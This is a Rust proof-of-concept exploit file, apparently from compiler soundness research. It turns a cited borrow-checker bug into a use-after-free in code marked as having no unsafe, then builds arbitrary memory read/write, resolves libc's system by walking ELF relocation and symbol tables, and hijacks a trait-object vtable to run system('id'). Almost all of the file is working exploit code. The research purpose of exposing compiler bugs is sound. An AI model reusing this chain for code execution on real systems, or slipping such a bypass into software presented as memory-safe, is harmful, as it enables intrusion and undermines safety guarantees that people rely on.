// Safe-Rust RCE PoC built on the borrowck UAF from soundness-lab
// (repros/13_stale_replace_overlap.rs, rust-lang/rust#160525).
// Linux x86_64 counterpart of src/main.rs.
//
// Chain:
//   1. `alias` is a &mut to a dead array slot (#160525), so mem::replace reads
//      the stale Box<u64> value into `old` (dangling Box) and writes a fresh
//      Box into the slot.
//   2. The freed 8-byte chunk is reused by `Box::new(inner)` (outer Box<Box<u64>>,
//      same 0x20 tcache bin in glibc malloc). `old` overlaps the outer box and
//      can rewrite its inner pointer -> arbitrary u64 read/write via `**victim`.
//   3. Safe ELF parsing (program headers, dynamic table, GOT relocations and
//      dynamic symbols) over arbitrary read finds a resolved libc function,
//      the libc base, and the address of `system`.
//   4. Overwrite a stack `Box<dyn Runner>` fat pointer: data -> "id\0",
//      vtable -> fake vtable whose method slot is `system`. Dynamic dispatch
//      calls system(cmd) with RDI = data pointer (SysV x86_64 ABI).
//
// No `unsafe` anywhere. Linux x86_64, rustc 1.99.0 (bug still present).
#![forbid(unsafe_code)]

use std::ffi::CString;
use std::io::Write;
use std::mem;

const ELF_MAGIC: u32 = 0x464c_457f; // "\x7fELF" little-endian

struct ArbRw {
    /// Dangling Box<u64> pointing to the chunk reused by `victim`'s outer box.
    old: Box<u64>,
    /// Outer allocation lives at the freed chunk; its inner pointer is read/written via `old`.
    victim: Box<Box<u64>>,
}

impl ArbRw {
    fn new() -> Self {
        let replacement = Box::new(0u64);
        let inner = Box::new(0x1122334455667788u64);

        let mut arr = [[Box::new(0x1111111111111111u64)]];
        // Borrowck bug #160525: `arr` is moved out and dropped in the index
        // expression, yet `arr[0][..]` is still treated as a live place.
        let alias = &mut arr[0][{ let [row] = arr; drop(row); 0 }];
        let old = mem::replace(alias, replacement);

        // Allocate the outer Box<Box<u64>> after the free: glibc's tcache
        // returns the just-freed 0x20 chunk, so `old` now aliases `victim`'s
        // pointer field.
        let victim = Box::new(inner);
        Self { old, victim }
    }

    #[inline(never)]
    fn read64(&mut self, addr: usize) -> u64 {
        *self.old = addr as u64;
        let v = std::hint::black_box(&mut self.victim);
        let inner: &mut Box<u64> = &mut **v;
        **inner
    }

    #[inline(never)]
    fn write64(&mut self, addr: usize, val: u64) {
        *self.old = addr as u64;
        let v = std::hint::black_box(&mut self.victim);
        let inner: &mut Box<u64> = &mut **v;
        **inner = val;
    }

    fn read_u8(&mut self, addr: usize) -> u8 {
        let base = addr & !7;
        let v = self.read64(base);
        ((v >> ((addr & 7) * 8)) & 0xff) as u8
    }

    fn read_u16(&mut self, addr: usize) -> u16 {
        self.read_u8(addr) as u16 | ((self.read_u8(addr + 1) as u16) << 8)
    }

    fn read_u32(&mut self, addr: usize) -> u32 {
        let mut v = 0u32;
        for i in 0..4 {
            v |= (self.read_u8(addr + i) as u32) << (i * 8);
        }
        v
    }

    fn read_u64(&mut self, addr: usize) -> u64 {
        let mut v = 0u64;
        for i in 0..8 {
            v |= (self.read_u8(addr + i) as u64) << (i * 8);
        }
        v
    }
}

#[inline(never)]
fn anchor() -> u64 {
    std::hint::black_box(0x1234)
}

/// Walk down 4 KiB-aligned boundaries until the ELF header is found.
fn find_elf_base(arb: &mut ArbRw, addr: usize) -> usize {
    let mut base = addr & !0xFFF;
    for _ in 0..0x40000 {
        if arb.read_u32(base) == ELF_MAGIC {
            return base;
        }
        base = base.checked_sub(0x1000).expect("ELF base not found");
    }
    panic!("ELF base not found for {:#x}", addr);
}

/// Translate a dynamic-table pointer/offset to an absolute address.
/// PIE/shared objects keep small relative offsets; ld.so may also have
/// already relocated the in-memory dynamic entry to an absolute address.
fn norm(base: usize, v: u64) -> usize {
    let v = v as usize;
    if v == 0 {
        0
    } else if v < base {
        base.wrapping_add(v)
    } else {
        v
    }
}

#[derive(Default)]
struct ElfDyn {
    strtab: usize,
    symtab: usize,
    strsz: usize,
    syment: usize,
    rela: usize,
    relasz: usize,
    relaent: usize,
    jmprel: usize,
    pltrelsz: usize,
    hash: usize,
    gnu_hash: usize,
}

fn parse_dynamic(arb: &mut ArbRw, base: usize) -> Option<ElfDyn> {
    if arb.read_u32(base) != ELF_MAGIC {
        return None;
    }
    // EI_CLASS = ELFCLASS64, e_machine = EM_X86_64
    if arb.read_u8(base + 4) != 2 || arb.read_u16(base + 18) != 0x3E {
        return None;
    }

    let phoff = arb.read_u64(base + 32) as usize;
    let phentsize = arb.read_u16(base + 54) as usize;
    let phnum = arb.read_u16(base + 56) as usize;
    if phoff == 0 || phentsize < 56 || phnum == 0 {
        return None;
    }

    let mut dyn_ptr = 0usize;
    for i in 0..phnum {
        let ph = base + phoff + i * phentsize;
        // PT_DYNAMIC = 2
        if arb.read_u32(ph) == 2 {
            dyn_ptr = norm(base, arb.read_u64(ph + 16));
            break;
        }
    }
    if dyn_ptr == 0 {
        return None;
    }

    let mut d = ElfDyn::default();
    for i in 0..512 {
        let e = dyn_ptr + i * 16;
        let tag = arb.read_u64(e);
        let val = arb.read_u64(e + 8);
        match tag {
            0 => break,
            2 => d.pltrelsz = val as usize,          // DT_PLTRELSZ
            4 => d.hash = norm(base, val),           // DT_HASH
            5 => d.strtab = norm(base, val),         // DT_STRTAB
            6 => d.symtab = norm(base, val),         // DT_SYMTAB
            7 => d.rela = norm(base, val),           // DT_RELA
            8 => d.relasz = val as usize,            // DT_RELASZ
            9 => d.relaent = val as usize,           // DT_RELAENT
            10 => d.strsz = val as usize,            // DT_STRSZ
            11 => d.syment = val as usize,           // DT_SYMENT
            23 => d.jmprel = norm(base, val),        // DT_JMPREL
            0x6ffffef5 => d.gnu_hash = norm(base, val), // DT_GNU_HASH
            _ => {}
        }
    }
    Some(d)
}

/// Number of entries in .dynsym, derived from DT_HASH or DT_GNU_HASH.
fn symbol_count(arb: &mut ArbRw, d: &ElfDyn) -> usize {
    if d.hash != 0 {
        let n = arb.read_u32(d.hash + 4) as usize; // nchain
        if n > 0 && n <= 1_000_000 {
            return n;
        }
    }
    if d.gnu_hash != 0 {
        let nbuckets = arb.read_u32(d.gnu_hash) as usize;
        let symoffset = arb.read_u32(d.gnu_hash + 4) as usize;
        let bloom_size = arb.read_u32(d.gnu_hash + 8) as usize;
        if nbuckets == 0 || nbuckets > (1 << 20) || bloom_size > (1 << 20) {
            return 0;
        }
        // Elf64 header (16 bytes) + bloom (8 bytes each) + buckets + chains.
        let buckets = d.gnu_hash + 16 + bloom_size * 8;
        let chains = buckets + nbuckets * 4;
        let mut max_sym = 0usize;
        for i in 0..nbuckets {
            let b = arb.read_u32(buckets + i * 4) as usize;
            if b > max_sym {
                max_sym = b;
            }
        }
        if max_sym < symoffset {
            return symoffset;
        }
        let mut idx = max_sym;
        loop {
            let chain = arb.read_u32(chains + (idx - symoffset) * 4);
            if chain & 1 != 0 {
                break;
            }
            idx += 1;
            if idx > symoffset + 1_000_000 {
                return 0;
            }
        }
        return idx + 1;
    }
    0
}

fn cstr_eq(arb: &mut ArbRw, addr: usize, want: &str) -> bool {
    for (i, b) in want.as_bytes().iter().enumerate() {
        if arb.read_u8(addr + i) != *b {
            return false;
        }
    }
    arb.read_u8(addr + want.len()) == 0
}

fn find_export(arb: &mut ArbRw, base: usize, want: &str) -> Option<usize> {
    let d = parse_dynamic(arb, base)?;
    if d.strtab == 0 || d.symtab == 0 {
        return None;
    }
    let syment = if d.syment >= 24 { d.syment } else { 24 };
    let count = symbol_count(arb, &d);
    for i in 0..count {
        let sym = d.symtab + i * syment;
        let st_name = arb.read_u32(sym) as usize;
        let st_info = arb.read_u8(sym + 4);
        let st_shndx = arb.read_u16(sym + 6);
        if st_shndx == 0 {
            continue; // undefined symbol
        }
        let st_type = st_info & 0xf;
        // STT_FUNC = 2, STT_GNU_IFUNC = 10
        if st_type != 2 && st_type != 10 {
            continue;
        }
        if st_name == 0 || (d.strsz != 0 && st_name >= d.strsz) {
            continue;
        }
        if cstr_eq(arb, d.strtab + st_name, want) {
            let st_value = arb.read_u64(sym + 8) as usize;
            if st_value != 0 {
                return Some(base.wrapping_add(st_value));
            }
        }
    }
    None
}

/// Scan R_X86_64_{64,GLOB_DAT,JUMP_SLOT} relocations of the main executable,
/// follow resolved GOT slots to their loaded ELF modules, and look for a
/// module exporting `system` (libc).
fn find_system_via_got(
    arb: &mut ArbRw,
    exe_base: usize,
) -> Option<(usize, usize, Vec<usize>)> {
    let d = parse_dynamic(arb, exe_base)?;
    let syment = if d.syment >= 24 { d.syment } else { 24 };
    if d.symtab == 0 {
        return None;
    }

    let mut tables = [(d.rela, d.relasz, d.relaent), (d.jmprel, d.pltrelsz, 24)];
    let mut tried: Vec<usize> = Vec::new();
    for (addr, size, ent) in tables.iter_mut() {
        if *addr == 0 || *size == 0 {
            continue;
        }
        let ent = if *ent >= 24 { *ent } else { 24 };
        let n = *size / ent;
        for i in 0..n {
            let e = *addr + i * ent;
            let r_offset = arb.read_u64(e);
            let r_info = arb.read_u64(e + 8);
            let r_type = (r_info & 0xffff_ffff) as u32;
            // R_X86_64_64 = 1, R_X86_64_GLOB_DAT = 6, R_X86_64_JUMP_SLOT = 7
            if r_type != 1 && r_type != 6 && r_type != 7 {
                continue;
            }
            let sym_idx = (r_info >> 32) as usize;
            if sym_idx == 0 || r_offset == 0 {
                continue;
            }
            let sym = d.symtab + sym_idx * syment;
            let st_info = arb.read_u8(sym + 4);
            let st_type = st_info & 0xf;
            if st_type != 2 && st_type != 10 {
                continue;
            }
            let got = norm(exe_base, r_offset);
            let func = arb.read_u64(got) as usize;
            if func < 0x10000 {
                continue; // unresolved weak symbol
            }
            let mb = find_elf_base(arb, func);
            if tried.contains(&mb) {
                continue;
            }
            tried.push(mb);
            if let Some(sys) = find_export(arb, mb, "system") {
                return Some((sys, mb, tried));
            }
        }
    }
    None
}

trait Runner {
    fn run(&self) -> i32;
}

struct Real;

impl Runner for Real {
    fn run(&self) -> i32 {
        println!("[real run]");
        12345
    }
}

/// Keep dynamic dispatch alive: never inlined, opaque receiver.
#[inline(never)]
fn invoke(r: &mut Box<dyn Runner>) -> i32 {
    r.run()
}

fn main() {
    // --- 1. UAF -> overlapping Box -> arbitrary read/write -------------------
    let mut arb = ArbRw::new();

    let marker = std::hint::black_box(0xCAFEBABE_12345678u64);
    let marker_addr = &marker as *const u64 as usize;
    assert_eq!(arb.read_u64(marker_addr), 0xCAFEBABE_12345678);
    arb.write64(marker_addr, 0xDEADBEEF_0BADF00D);
    assert_eq!(marker, 0xDEADBEEF_0BADF00D);

    // --- 2. Resolve libc!system via ELF parsing ------------------------------
    let anchor_fn: fn() -> u64 = anchor;
    let anchor_addr = anchor_fn as usize;
    let exe_base = find_elf_base(&mut arb, anchor_addr);
    println!("[+] exe base:  {exe_base:#x}");

    let dyn_info = parse_dynamic(&mut arb, exe_base).expect("exe has no PT_DYNAMIC");
    let rela_ent = if dyn_info.relaent >= 24 { dyn_info.relaent } else { 24 };
    let reloc_count = dyn_info.relasz / rela_ent + dyn_info.pltrelsz / 24;
    println!("[+] imports:   {reloc_count} dynamic relocations");

    let (system_addr, libc_base, modules) =
        find_system_via_got(&mut arb, exe_base).expect("system export not found");
    println!("[+] system:    {system_addr:#x} (module {libc_base:#x})");
    println!("[+] modules:   {:x?}", modules);

    // --- 3. Overwrite fat pointer of Box<dyn Runner> -------------------------
    let mut runner: Box<dyn Runner> = Box::new(Real);
    let obj_addr = &mut runner as *mut Box<dyn Runner> as usize;
    let vtable = arb.read_u64(obj_addr + 8) as usize;
    println!("[+] vtable:    {vtable:#x} (method slot = {:#x})", arb.read_u64(vtable + 24));

    let cmd = CString::new("id").unwrap();
    let cmd_ptr = cmd.as_ptr() as usize;

    // Vtable layout for a single-method trait:
    // [0] drop_in_place, [1] size, [2] align, [3] run.
    let mut fake_vtable: Vec<u64> = vec![0u64; 8];
    fake_vtable[3] = system_addr as u64;
    let fake_ptr = fake_vtable.as_ptr() as usize;

    arb.write64(obj_addr, cmd_ptr as u64);      // data pointer -> "id\0"
    arb.write64(obj_addr + 8, fake_ptr as u64); // vtable -> fake_vtable

    // --- 4. Call system("id") through dynamic dispatch -----------------------
    let r = std::hint::black_box(&mut runner);
    let _ = std::io::stdout().flush();
    let ret = invoke(r);
    println!("[+] system(\"id\") returned {ret}");

    // Do not drop objects whose pointers were corrupted (avoids double free).
    mem::forget(runner);
    mem::forget(arb);
}
